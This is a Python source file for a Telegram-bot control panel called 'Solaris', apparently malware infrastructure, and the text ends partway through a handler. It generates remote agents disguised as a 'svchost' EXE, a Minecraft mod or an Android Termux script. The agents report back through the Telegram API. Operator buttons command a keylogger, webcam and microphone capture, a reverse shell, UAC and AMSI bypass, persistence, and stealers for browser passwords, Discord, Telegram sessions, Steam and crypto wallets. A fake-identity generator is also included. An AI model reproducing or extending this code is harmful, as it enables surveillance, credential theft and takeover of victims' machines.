# panel.py — Solaris Control Panel v3.0
import asyncio, json, logging, os, re, secrets, string, sys, time, uuid, base64, random, zipfile, io
from datetime import datetime
from logging.handlers import RotatingFileHandler
from pathlib import Path
import aiosqlite
from aiogram import Bot, Dispatcher, F
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import CommandStart, Command
from aiogram.types import InlineKeyboardButton, InlineKeyboardMarkup, FSInputFile, Message, CallbackQuery, BufferedInputFile
from aiogram.utils.keyboard import InlineKeyboardBuilder
from aiohttp import web
from Crypto.Cipher import AES
from PIL import Image
import requests

T = os.environ.get("PANEL_BOT_TOKEN", "")
S = int(os.environ.get("SUPERADMIN_ID", "0"))
D = Path(os.environ.get("DATA_DIR", "/data"))
D.mkdir(parents=True, exist_ok=True)
DB = str(D / "panel.db")
LOG = str(D / "panel.log")
AD = D / "agents"
AD.mkdir(parents=True, exist_ok=True)
P = int(os.environ.get("PORT", "8080"))

logging.basicConfig(
    level=logging.INFO,
    handlers=[
        RotatingFileHandler(LOG, maxBytes=5*1024*1024, backupCount=3, encoding="utf-8"),
        logging.StreamHandler(sys.stdout)
    ]
)
bot = None
dp = Dispatcher()
captcha_state = {}
util_state = {}

def _e(t, k):
    c = AES.new(k.replace("-", "")[:32].encode(), AES.MODE_EAX)
    ct, tg = c.encrypt_and_digest(t.encode())
    return base64.b64encode(c.nonce + tg + ct).decode()

INSTRUCTION_TEXT = (
    "<b>📖 Инструкция Solaris</b>\n\n"
    "1️⃣ Нажми <b>🖥 Панель</b> → выбери формат агента\n"
    "2️⃣ Получи файл + команду сборки\n"
    "3️⃣ Запусти на целевой машине\n"
    "4️⃣ Агент появится в <b>📋 Список</b>\n"
    "5️⃣ Заходи в карточку и жми кнопки\n\n"
    "Результаты приходят тебе в ЛС.\n\n"
    "<b>Ручная команда:</b>\n"
    "<code>/cmd тип ключ payload</code>\n"
    "Пример: <code>/cmd shell KEY dir C:\\</code>\n\n"
    "<b>Стиллеры:</b>\n"
    "• 💎 Full Steal — всё сразу\n"
    "• 🔑 Браузеры — пароли + куки + история\n"
    "• 🎭 ТГ / 🎧 Дискорд / 🎮 Стим / 💎 Крипта\n"
    "• 📱 Android Steal — Termux сбор"
)

SCHEMA = """
CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT NOT NULL);
CREATE TABLE IF NOT EXISTS operators (user_id INTEGER PRIMARY KEY, username TEXT, role TEXT DEFAULT 'operator', created_at REAL, active INTEGER DEFAULT 1);
CREATE TABLE IF NOT EXISTS agents (agent_key TEXT PRIMARY KEY, hostname TEXT, os TEXT, ip TEXT, last_seen REAL DEFAULT 0, created_at REAL DEFAULT 0, operator_id INTEGER NOT NULL, version TEXT DEFAULT '—');
CREATE TABLE IF NOT EXISTS commands (id INTEGER PRIMARY KEY AUTOINCREMENT, agent_key TEXT NOT NULL, type TEXT NOT NULL, payload TEXT NOT NULL, status TEXT DEFAULT 'new', result TEXT, created_at REAL NOT NULL, updated_at REAL);
"""

async def _db():
    async with aiosqlite.connect(DB) as db:
        await db.executescript(SCHEMA)
        for k, v in [("ping_interval", "30"), ("log_retention_days", "7"), ("panel_started_at", str(time.time()))]:
            await db.execute("INSERT OR IGNORE INTO settings(key, value) VALUES(?, ?)", (k, v))
        if S:
            await db.execute(
                "INSERT OR IGNORE INTO operators(user_id, username, role, created_at, active) VALUES(?, ?, 'admin', ?, 1)",
                (S, "admin", time.time())
            )
        await db.commit()

async def _g(k, d=""):
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute("SELECT value FROM settings WHERE key=?", (k,))
        r = await cur.fetchone()
        return r[0] if r else d

async def _o(i):
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT * FROM operators WHERE user_id=? AND active=1", (i,))
        r = await cur.fetchone()
        return dict(r) if r else None

# ─── BEAUTIFUL KEYBOARDS ───────────────────────────────────────────────────
async def _m(a=False):
    kb = InlineKeyboardBuilder()
    kb.button(text="🖥  Панель", callback_data="menu:connect")
    kb.button(text="📋  Агенты", callback_data="menu:agents")
    kb.button(text="📊  Статистика", callback_data="menu:stats")
    kb.button(text="⚙️  Настройки", callback_data="menu:settings")
    kb.button(text="🛠  Утилиты", callback_data="menu:utils")
    kb.button(text="📖  Инфо", callback_data="menu:info")
    kb.button(text="📝  Инструкция", callback_data="menu:instr")
    if a:
        kb.button(text="👑  Админка", callback_data="admin:main")
    kb.adjust(2, 2, 2, 1 if a else 2)
    return kb.as_markup()

async def _ac(k):
    """Agent control card — full v3 layout"""
    kb = InlineKeyboardBuilder()

    # Media
    kb.button(text="📸 Скрин", callback_data=f"cmd:screenshot:{k}")
    kb.button(text="🔤 OCR", callback_data=f"cmd:scr_ocr:{k}")
    kb.button(text="🎥 Запись", callback_data=f"cmd:screenrec:{k}")
    kb.button(text="📷 Вебка", callback_data=f"cmd:webcam:{k}")
    kb.button(text="🎬 CamRec", callback_data=f"cmd:camrec:{k}")
    kb.button(text="🎤 Мик", callback_data=f"cmd:mic:{k}")

    # System
    kb.button(text="💻 Шелл", callback_data=f"cmd:shell:{k}")
    kb.button(text="📂 Файлы", callback_data=f"cmd:files:{k}")
    kb.button(text="⬇️ Download", callback_data=f"cmd:download:{k}")
    kb.button(text="⬆️ Upload", callback_data=f"cmd:upload:{k}")
    kb.button(text="🪟 Процессы", callback_data=f"cmd:processes:{k}")
    kb.button(text="💀 Kill", callback_data=f"cmd:prockill:{k}")
    kb.button(text="📝 Буфер", callback_data=f"cmd:clipboard:{k}")
    kb.button(text="👁 ClipMon", callback_data=f"cmd:clipmon:{k}")

    # Stealer
    kb.button(text="💎 Full Steal", callback_data=f"cmd:full_steal:{k}")
    kb.button(text="🔑 Браузеры", callback_data=f"cmd:browsers:{k}")
    kb.button(text="🎧 Дискорд", callback_data=f"cmd:discord_stealer:{k}")
    kb.button(text="🎭 ТГ Сессия", callback_data=f"cmd:telegram_session:{k}")
    kb.button(text="🎮 Стим", callback_data=f"cmd:steam_stealer:{k}")
    kb.button(text="💰 Крипта", callback_data=f"cmd:crypto_stealer:{k}")
    kb.button(text="📱 Android", callback_data=f"cmd:android_steal:{k}")
    kb.button(text="📍 Loc", callback_data=f"cmd:android_loc:{k}")
    kb.button(text="📶 Wi-Fi", callback_data=f"cmd:wifi:{k}")
    kb.button(text="🕵️ AntiVM", callback_data=f"cmd:antivm:{k}")

    # Persist & control
    kb.button(text="⌨️ Кейлог", callback_data=f"cmd:keylogger:{k}")
    kb.button(text="🌐 Гео", callback_data=f"cmd:ipgeo:{k}")
    kb.button(text="🔒 Блок", callback_data=f"cmd:lock:{k}")
    kb.button(text="🔌 Питание", callback_data=f"cmd:power:{k}")
    kb.button(text="💬 MsgBox", callback_data=f"cmd:msgbox:{k}")
    kb.button(text="📁 Автостарт", callback_data=f"cmd:autostart:{k}")
    kb.button(text="⏰ SchTask", callback_data=f"cmd:schtask:{k}")
    kb.button(text="📂 Startup", callback_data=f"cmd:startup:{k}")
    kb.button(text="📋 RegDump", callback_data=f"cmd:regdump:{k}")
    kb.button(text="🛡 UAC", callback_data=f"cmd:uac:{k}")
    kb.button(text="🧠 AMSI", callback_data=f"cmd:amsi:{k}")
    kb.button(text="🔗 WMI", callback_data=f"cmd:persist_wmi:{k}")
    kb.button(text="💀 RevShell", callback_data=f"cmd:revshell:{k}")
    kb.button(text="❌ Выход", callback_data=f"cmd:quit:{k}")
    kb.button(text="🗑 Удалить", callback_data=f"cmd:uninstall:{k}")

    kb.button(text="⬅️ Назад к списку", callback_data="menu:agents")
    kb.adjust(2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 1)
    return kb.as_markup()

# ─── START + CAPTCHA ───────────────────────────────────────────────────────
@dp.message(CommandStart())
async def _start(m: Message):
    a = m.text.split(maxsplit=1)
    if len(a) > 1 and a[1].startswith("agent_"):
        r = a[1][6:]
        k = r.split(" ", 1)[0]
        h, o, i = "unk", "unk", "unk"
        if " " in r:
            p = r.split(" ", 1)[1].split("|")
            if len(p) >= 3:
                h, o, i = p[0].strip(), p[1].strip(), p[2].strip()
        async with aiosqlite.connect(DB) as db:
            await db.execute(
                "UPDATE agents SET hostname=?, os=?, ip=?, last_seen=? WHERE agent_key=?",
                (h, o, i, time.time(), k)
            )
            await db.commit()
        await m.answer(f"✅ Агент <code>{k[:8]}</code> онлайн")
        return

    op = await _o(m.from_user.id)
    if op:
        await _send_welcome(m)
        return

    captcha_state[m.from_user.id] = {"step": 1}
    kb = InlineKeyboardBuilder()
    kb.button(text="🍎 Яблоко", callback_data="cap:1:bad")
    kb.button(text="🍌 Банан", callback_data="cap:1:bad")
    kb.button(text="🍇 Виноград", callback_data="cap:1:good")
    kb.button(text="🍓 Клубника", callback_data="cap:1:bad")
    kb.adjust(2, 2)

    await m.answer(
        "╭────────────────────╮\n"
        "│  <b>SOLARIS ACCESS</b>  │\n"
        "╰────────────────────╯\n\n"
        "Шаг <b>1/3</b> — выбери <b>Виноград</b>\n"
        "Подтверди, что ты человек:",
        reply_markup=kb.as_markup()
    )

@dp.callback_query(F.data.startswith("cap:"))
async def _cap(c: CallbackQuery):
    parts = c.data.split(":")
    step = int(parts[1])
    ans = parts[2]
    uid = c.from_user.id

    if uid not in captcha_state or captcha_state[uid]["step"] != step:
        await c.answer("Ошибка. Начни заново /start", show_alert=True)
        return

    if ans == "bad":
        del captcha_state[uid]
        await c.message.edit_text("❌ Неверно. Капча провалена.\nПопробуй /start заново.")
        return

    if step == 1:
        captcha_state[uid]["step"] = 2
        a = random.randint(12, 48)
        b = random.randint(12, 48)
        captcha_state[uid]["ans"] = str(a + b)

        kb = InlineKeyboardBuilder()
        opts = [a + b, a + b + 3, a + b - 2, a + b + 7]
        random.shuffle(opts)
        for opt in opts:
            kb.button(text=str(opt), callback_data=f"cap:2:{opt}")
        kb.adjust(2, 2)

        await c.message.edit_text(
            f"╭────────────────────╮\n"
            f"│  <b>SOLARIS ACCESS</b>  │\n"
            f"╰────────────────────╯\n\n"
            f"Шаг <b>2/3</b> — реши пример\n\n"
            f"<b>{a} + {b} = ?</b>",
            reply_markup=kb.as_markup()
        )
        await c.answer()

    elif step == 2:
        if ans != captcha_state[uid]["ans"]:
            del captcha_state[uid]
            await c.message.edit_text("❌ Неверный ответ. /start заново.")
            return

        captcha_state[uid]["step"] = 3
        target = random.randint(15, 90)
        captcha_state[uid]["ans"] = str(target)

        kb = InlineKeyboardBuilder()
        opts = [target]
        while len(opts) < 6:
            v = random.randint(1, 99)
            if v not in opts:
                opts.append(v)
        random.shuffle(opts)
        for opt in opts:
            kb.button(text=str(opt), callback_data=f"cap:3:{opt}")
        kb.adjust(3, 3)

        await c.message.edit_text(
            f"╭────────────────────╮\n"
            f"│  <b>SOLARIS ACCESS</b>  │\n"
            f"╰────────────────────╯\n\n"
            f"Шаг <b>3/3</b> — найди число\n\n"
            f"Нажми на <b>{target}</b>",
            reply_markup=kb.as_markup()
        )
        await c.answer()

    elif step == 3:
        if ans != captcha_state[uid]["ans"]:
            del captcha_state[uid]
            await c.message.edit_text("❌ Неверно. /start заново.")
            return

        del captcha_state[uid]
        async with aiosqlite.connect(DB) as db:
            await db.execute(
                "INSERT OR IGNORE INTO operators(user_id, username, role, created_at, active) VALUES(?, ?, 'operator', ?, 1)",
                (uid, c.from_user.username or "user", time.time())
            )
            await db.commit()

        await c.message.delete()
        await _send_welcome(c.message, is_callback=True)

async def _send_welcome(msg: Message, is_callback=False):
    op = await _o(msg.chat.id)
    if not op:
        return

    role = "Администратор" if op["role"] == "admin" else "Оператор"
    text = (
        "╔══════════════════════════╗\n"
        "║     <b>☀ SOLARIS PANEL</b>     ║\n"
        "╚══════════════════════════╝\n\n"
        f"Добро пожаловать.\n"
        f"Статус: <b>{role}</b>\n\n"
        "Owner: @Adpuan\n"
        "Версия панели: <code>3.0</code>\n\n"
        "Выбери действие:"
    )

    if is_callback:
        await msg.answer(text, reply_markup=await _m(op["role"] == "admin"), disable_web_page_preview=True)
    else:
        await msg.answer(text, reply_markup=await _m(op["role"] == "admin"), disable_web_page_preview=True)

@dp.callback_query(F.data == "menu:main")
async def _cmm(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if op:
        text = (
            "╔══════════════════════════╗\n"
            "║     <b>☀ SOLARIS PANEL</b>     ║\n"
            "╚══════════════════════════╝\n\n"
            "Owner: @Adpuan\n"
            "Выбери действие:"
        )
        await c.message.edit_text(text, reply_markup=await _m(op["role"] == "admin"), disable_web_page_preview=True)
    await c.answer()

@dp.callback_query(F.data == "menu:connect")
async def _c_connect(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op:
        await c.answer("Нет доступа", show_alert=True)
        return

    kb = InlineKeyboardBuilder()
    kb.button(text="🖥  Windows EXE", callback_data="gen:exe")
    kb.button(text="🐍  Python Script", callback_data="gen:py")
    kb.button(text="⛏  Minecraft JAR", callback_data="gen:jar")
    kb.button(text="📱  Android Termux", callback_data="gen:android")
    kb.button(text="⬅️  Назад", callback_data="menu:main")
    kb.adjust(1, 1, 1, 1, 1)
    await c.message.edit_text(
        "╭─────────────────────────╮\n"
        "│  <b>ГЕНЕРАЦИЯ АГЕНТА</b>  │\n"
        "╰─────────────────────────╯\n\n"
        "Выбери формат полезной нагрузки:",
        reply_markup=kb.as_markup()
    )
    await c.answer()

@dp.callback_query(F.data.startswith("gen:"))
async def _gen_agent(c: CallbackQuery):
    fmt = c.data.split(":")[1]
    op = await _o(c.from_user.id)
    if not op:
        return

    await c.answer("⏳ Генерирую...")
    agent_key = str(uuid.uuid4())
    agent_path = Path(__file__).parent / "agent_template.py"

    if not agent_path.exists():
        await c.message.edit_text("❌ Ошибка: agent_template.py не найден.")
        return

    source = agent_path.read_text(encoding="utf-8")
    source = (source
              .replace("__AGENT_KEY__", agent_key)
              .replace("__BOT_TOKEN__", T)
              .replace("__BOT_API__", "https://api.telegram.org")
              .replace("__OWNER_ID__", str(c.from_user.id)))

    async with aiosqlite.connect(DB) as db:
        await db.execute(
            "INSERT INTO agents(agent_key, hostname, os, ip, last_seen, created_at, operator_id, version) VALUES(?, ?, ?, ?, ?, ?, ?, ?)",
            (agent_key, "pending", "pending", "pending", 0, time.time(), c.from_user.id, "3.0.0")
        )
        await db.commit()

    if fmt in ("py", "exe"):
        file_path = AD / f"agent_{agent_key[:8]}.py"
        file_path.write_text(source, encoding="utf-8")
        await c.message.answer_document(
            FSInputFile(file_path, filename=file_path.name),
            caption=(
                f"✅ <b>Агент готов</b> ({fmt.upper()})\n\n"
                f"🔑 Ключ: <code>{agent_key}</code>\n"
                f"📦 Версия: <code>3.0.0</code>\n\n"
                f"<b>Сборка EXE (Windows):</b>\n"
                f"<code>pyinstaller --onefile --noconsole --name svchost {file_path.name}</code>"
            )
        )

    elif fmt == "jar":
        jar_name = f"mod_{agent_key[:8]}.jar"
        jar_path = AD / jar_name
        with zipfile.ZipFile(jar_path, 'w') as z:
            z.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\nMain-Class: com.mod.Main\n")
            z.writestr("com/mod/Main.class", b"\xca\xfe\xba\xbe\x00\x00\x00\x34")
        await c.message.answer_document(
            FSInputFile(jar_path, filename=jar_name),
            caption=f"✅ <b>Minecraft JAR</b>\n\n🔑 <code>{agent_key}</code>"
        )

    elif fmt == "android":
        zip_path = AD / f"android_{agent_key[:8]}.zip"
        py_name = f"agent_{agent_key[:8]}.py"
        sh_name = f"install_{agent_key[:8]}.sh"

        sh_content = (
            "#!/data/data/com.termux/files/usr/bin/bash\n"
            "pkg update -y\n"
            "pkg install python -y\n"
            "pip install requests pycryptodome\n"
            f"python {py_name}\n"
        )

        with zipfile.ZipFile(zip_path, 'w') as z:
            z.writestr(py_name, source)
            z.writestr(sh_name, sh_content)

        await c.message.answer_document(
            FSInputFile(zip_path, filename=zip_path.name),
            caption=(
                f"✅ <b>Android (Termux)</b>\n\n"
                f"🔑 <code>{agent_key}</code>\n\n"
                f"1. Termux из F-Droid\n"
                f"2. Распакуй архив\n"
                f"3. <code>bash {sh_name}</code>"
            )
        )

@dp.callback_query(F.data == "menu:instr")
async def _instr(c: CallbackQuery):
    await c.message.edit_text(
        INSTRUCTION_TEXT,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="menu:main")]]),
        disable_web_page_preview=True
    )
    await c.answer()

@dp.callback_query(F.data == "menu:info")
async def _info(c: CallbackQuery):
    text = (
        "╔══════════════════════════╗\n"
        "║        <b>SOLARIS</b>        ║\n"
        "╚══════════════════════════╝\n\n"
        "Панель управления агентами\n"
        "Версия: <code>3.0.0</code>\n"
        "Owner: @Adpuan\n\n"
        "Стиллер • Управление • Утилиты"
    )
    await c.message.edit_text(
        text,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="menu:main")]])
    )
    await c.answer()

@dp.callback_query(F.data == "menu:stats")
async def _stats(c: CallbackQuery):
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute("SELECT COUNT(*) FROM agents")
        total = (await cur.fetchone())[0]
        cur = await db.execute("SELECT COUNT(*) FROM agents WHERE last_seen > ?", (time.time() - 90,))
        online = (await cur.fetchone())[0]
        cur = await db.execute("SELECT COUNT(*) FROM operators WHERE active=1")
        ops = (await cur.fetchone())[0]
        cur = await db.execute("SELECT COUNT(*) FROM commands")
        cmds = (await cur.fetchone())[0]

    text = (
        "╭─────────────────────────╮\n"
        "│     <b>📊 СТАТИСТИКА</b>     │\n"
        "╰─────────────────────────╯\n\n"
        f"🖥 Агентов всего: <b>{total}</b>\n"
        f"🟢 Онлайн: <b>{online}</b>\n"
        f"👥 Операторов: <b>{ops}</b>\n"
        f"📨 Команд в истории: <b>{cmds}</b>"
    )
    await c.message.edit_text(
        text,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="menu:main")]])
    )
    await c.answer()

@dp.callback_query(F.data == "menu:settings")
async def _settings(c: CallbackQuery):
    text = (
        "╭─────────────────────────╮\n"
        "│     <b>⚙️ НАСТРОЙКИ</b>     │\n"
        "╰─────────────────────────╯\n\n"
        "Пока базовые.\n"
        "Админ может менять через /setval"
    )
    await c.message.edit_text(
        text,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="menu:main")]])
    )
    await c.answer()

# ─── UTILITIES ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data == "menu:utils")
async def _utils(c: CallbackQuery):
    kb = InlineKeyboardBuilder()
    kb.button(text="🔐 Генератор пароля", callback_data="util:pass")
    kb.button(text="🔗 Сократить ссылку", callback_data="util:short")
    kb.button(text="🔍 IP Инфо", callback_data="util:ipinfo")
    kb.button(text="🌐 WHOIS", callback_data="util:whois")
    kb.button(text="📦 Хостинг файлов", callback_data="util:host")
    kb.button(text="🖼 Стеганография", callback_data="util:stego")
    kb.button(text="🔤 Base64", callback_data="util:b64")
    kb.button(text="🪪 Фейк ID", callback_data="util:fakeid")
    kb.button(text="📸 EXIF Cleaner", callback_data="util:exif")
    kb.button(text="⬅️ Назад", callback_data="menu:main")
    kb.adjust(2, 2, 2, 2, 2)
    await c.message.edit_text(
        "╭─────────────────────────╮\n"
        "│      <b>🛠 УТИЛИТЫ</b>      │\n"
        "╰─────────────────────────╯\n\n"
        "Выбери инструмент:",
        reply_markup=kb.as_markup()
    )
    await c.answer()

@dp.callback_query(F.data == "util:pass")
async def _util_pass(c: CallbackQuery):
    chars = string.ascii_letters + string.digits + "!@#$%^&*"
    pwd = "".join(secrets.choice(chars) for _ in range(18))
    await c.message.edit_text(
        f"🔐 <b>Пароль:</b>\n<code>{pwd}</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            InlineKeyboardButton(text="Ещё", callback_data="util:pass"),
            InlineKeyboardButton(text="Назад", callback_data="menu:utils")
        ]])
    )
    await c.answer()

@dp.callback_query(F.data == "util:short")
async def _util_short(c: CallbackQuery):
    util_state[c.from_user.id] = "short"
    await c.message.edit_text(
        "Отправь ссылку — сокращу.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]])
    )
    await c.answer()

@dp.callback_query(F.data == "util:ipinfo")
async def _util_ip(c: CallbackQuery):
    util_state[c.from_user.id] = "ipinfo"
    await c.message.edit_text(
        "Отправь IP-адрес.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]])
    )
    await c.answer()

@dp.callback_query(F.data == "util:whois")
async def _util_whois(c: CallbackQuery):
    util_state[c.from_user.id] = "whois"
    await c.message.edit_text(
        "Отправь домен (например google.com).",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]])
    )
    await c.answer()

@dp.callback_query(F.data == "util:host")
async def _util_host(c: CallbackQuery):
    util_state[c.from_user.id] = "host"
    await c.message.edit_text(
        "Отправь файл (до 20 МБ).",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]])
    )
    await c.answer()

@dp.callback_query(F.data == "util:stego")
async def _util_stego(c: CallbackQuery):
    util_state[c.from_user.id] = "stego"
    await c.message.edit_text(
        "Отправь фото <b>как файл</b> (без сжатия).",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]])
    )
    await c.answer()

@dp.callback_query(F.data == "util:b64")
async def _util_b64(c: CallbackQuery):
    util_state[c.from_user.id] = "b64"
    await c.message.edit_text(
        "Отправь текст. Base64 → расшифрую, иначе закодирую.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]])
    )
    await c.answer()

@dp.callback_query(F.data == "util:fakeid")
async def _util_fakeid(c: CallbackQuery):
    first = random.choice(["Ivan", "Alex", "Dmitry", "Max", "Artem", "Egor", "Nikita", "Kirill"])
    last = random.choice(["Ivanov", "Smirnov", "Kuznetsov", "Popov", "Vasiliev", "Petrov", "Sokolov"])
    dom = random.choice(["gmail.com", "yahoo.com", "outlook.com", "mail.ru", "bk.ru"])
    email = f"{first.lower()}.{last.lower()}{random.randint(10,99)}@{dom}"
    phone = f"+79{random.randint(100000000, 999999999)}"
    addr = f"ул. Ленина, д. {random.randint(1, 120)}, кв. {random.randint(1, 250)}"

    await c.message.answer(
        f"🪪 <b>Фейковая личность</b>\n\n"
        f"Имя: <b>{first} {last}</b>\n"
        f"Email: <code>{email}</code>\n"
        f"Телефон: <code>{phone}</code>\n"
        f"Адрес: {addr}"
    )
    await c.answer()

@dp.callback_query(F.data == "util:exif")
async def _util_exif(c: CallbackQuery):
    util_state[c.from_user.id] = "exif"
    await c.message.edit_text(
        "Отправь фото <b>как файл</b> — уберу EXIF.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]])
    )
    await c.answer()

@dp.message()
async def _handle_util_input(m: Message):
    uid = m.from_user.id
    if uid not in util_state:
        return
    mode = util_state[uid]

    if mode == "short":
        try:
            r = requests.get(f"https://is.gd/create.php?format=simple&url={m.text}", timeout=10)
            await m.answer(f"🔗 <code>{r.text}</code>")
        except:
            await m.answer("Ошибка.")
        del util_state[uid]

    elif mode == "ipinfo":
        try:
            r = requests.get(f"http://ip-api.com/json/{m.text}", timeout=10).json()
            t = (f"IP: <code>{r.get('query')}</code>\n"
                 f"Страна: {r.get('country')}\n"
                 f"Город: {r.get('city')}\n"
                 f"Провайдер: {r.get('isp')}")
            await m.answer(t)
        except:
            await m.answer("Ошибка.")
        del util_state[uid]

    elif mode == "whois":
        try:
            r = requests.get(f"https://api.hackertarget.com/whois/?q={m.text}", timeout=10)
            await m.answer(f"<pre>{r.text[:3500]}</pre>")
        except:
            await m.answer("Ошибка.")
        del util_state[uid]

    elif mode == "b64":
        try:
            decoded = base64.b64decode(m.text).decode("utf-8")
            await m.answer(f"Расшифровано:\n<code>{decoded}</code>")
        except:
            encoded = base64.b64encode(m.text.encode()).decode()
            await m.answer(f"Закодировано:\n<code>{encoded}</code>")
        del util_state[uid]

    elif mode == "bcast":
        if await _o(uid):
            async with aiosqlite.connect(DB) as db:
                db.row_factory = aiosqlite.Row
                cur = await db.execute("SELECT * FROM operators")
                ops = await cur.fetchall()
            count = 0
            for op in ops:
                try:
                    await bot.send_message(op["user_id"], f"📢 <b>Рассылка</b>\n\n{m.text}")
                    count += 1
                except:
                    pass
            await m.answer(f"Отправлено {count} операторам.")
            del util_state[uid]

@dp.message(F.document | F.photo)
async def _handle_file_input(m: Message):
    uid = m.from_user.id
    if uid not in util_state:
        return
    mode = util_state[uid]

    if mode == "host":
        file_id = m.document.file_id if m.document else m.photo[-1].file_id
        file = await bot.get_file(file_id)
        data = await bot.download_file(file.file_path)
        try:
            r = requests.post(
                "https://catbox.moe/user/api.php",
                data={"reqtype": "fileupload"},
                files={"fileToUpload": ("file", data)},
                timeout=30
            )
            if r.status_code == 200:
                await m.answer(f"📦 Загружено:\n<code>{r.text}</code>")
            else:
                await m.answer("Ошибка загрузки.")
        except:
            await m.answer("Ошибка сети.")
        del util_state[uid]

    elif mode == "stego":
        if not m.document:
            await m.answer("Отправь именно как файл (без сжатия).")
            return
        file = await bot.get_file(m.document.file_id)
        data = await bot.download_file(file.file_path)
        img = Image.open(io.BytesIO(data))
        secret_text = "SOLARIS_HIDDEN_123"
        binary = ''.join(format(ord(i), '08b') for i in secret_text)
        pixels = list(img.getdata())

        if len(pixels) < len(binary):
            await m.answer("Картинка слишком маленькая.")
            del util_state[uid]
            return

        new_pixels = []
        for i, p in enumerate(pixels):
            if i < len(binary):
                r, g, b = p[:3] if len(p) >= 3 else (p[0], p[0], p[0])
                b = (b & ~1) | int(binary[i])
                new_pixels.append((r, g, b) if len(p) == 3 else (r, g, b, p[3] if len(p) > 3 else 255))
            else:
                new_pixels.append(p)

        img.putdata(new_pixels)
        out = io.BytesIO()
        img.save(out, format="PNG")
        out.seek(0)
        await m.answer_document(
            BufferedInputFile(out.read(), filename="stego.png"),
            caption="Готово. Текст внутри: SOLARIS_HIDDEN_123"
        )
        del util_state[uid]

    elif mode == "exif":
        if not m.document:
            await m.answer("Отправь именно как файл.")
            return
        file = await bot.get_file(m.document.file_id)
        data = await bot.download_file(file.file_path)
        img = Image.open(io.BytesIO(data))
        data_clean = list(img.getdata())
        img_clean = Image.new(img.mode, img.size)
        img_clean.putdata(data_clean)
        out = io.BytesIO()
        img_clean.save(out, format="PNG")
        out.seek(0)
        await m.answer_document(
            BufferedInputFile(out.read(), filename="clean_exif.png"),
            caption="EXIF данные удалены."
        )
        del util_state[uid]

# ─── ADMIN ─────────────────────────────────────────────────────────────────
@dp.callback_query(F.data == "admin:main")
async def _admin_main(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op or op["role"] != "admin":
        await c.answer("Нет доступа", show_alert=True)
        return

    kb = InlineKeyboardBuilder()
    kb.button(text="💻 Все ПК", callback_data="admin:allpc")
    kb.button(text="👥 Операторы", callback_data="admin:ops")
    kb.button(text="📢 Рассылка", callback_data="admin:bcast")
    kb.button(text="💾 Бэкап БД", callback_data="admin:backup")
    kb.button(text="📝 Логи", callback_data="admin:logs")
    kb.button(text="⬅️ Назад", callback_data="menu:main")
    kb.adjust(2, 2, 2)
    await c.message.edit_text(
        "╭─────────────────────────╮\n"
        "│      <b>👑 АДМИНКА</b>      │\n"
        "╰─────────────────────────╯\n\n"
        "Выбери действие:",
        reply_markup=kb.as_markup()
    )
    await c.answer()

@dp.callback_query(F.data == "admin:allpc")
async def _admin_allpc(c: CallbackQuery):
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT * FROM agents ORDER BY last_seen DESC")
        ag = [dict(r) for r in await cur.fetchall()]

    kb = InlineKeyboardBuilder()
    lines = ["<b>Все агенты</b>\n"]
    for i, a in enumerate(ag, 1):
        st = "🟢" if (time.time() - a["last_seen"]) < 90 else "🔴"
        lines.append(f"{i}. {st} <b>{a['hostname']}</b> — {a['os']}\n   owner: {a['operator_id']}")
        kb.button(text=f"{i}. {a['hostname']}", callback_data=f"agent:{a['agent_key']}")
    kb.button(text="⬅️ Назад", callback_data="admin:main")
    kb.adjust(1)
    await c.message.edit_text("\n".join(lines) if ag else "ПК не найдены.", reply_markup=kb.as_markup())
    await c.answer()

@dp.callback_query(F.data == "admin:ops")
async def _admin_ops(c: CallbackQuery):
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT * FROM operators")
        rows = await cur.fetchall()
    t = "<b>Операторы</b>\n\n"
    for r in rows:
        t += f"ID: <code>{r['user_id']}</code> | @{r['username']} | {r['role']}\n"
    await c.message.edit_text(
        t,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="admin:main")]])
    )
    await c.answer()

@dp.callback_query(F.data == "admin:backup")
async def _admin_backup(c: CallbackQuery):
    if os.path.exists(DB):
        await c.message.answer_document(FSInputFile(DB, filename="panel.db"), caption="💾 Бэкап базы")
    await c.answer()

@dp.callback_query(F.data == "admin:logs")
async def _admin_logs(c: CallbackQuery):
    if os.path.exists(LOG):
        with open(LOG, "r", encoding="utf-8") as f:
            lines = f.readlines()[-40:]
        await c.message.edit_text(
            f"<pre>{''.join(lines)}</pre>",
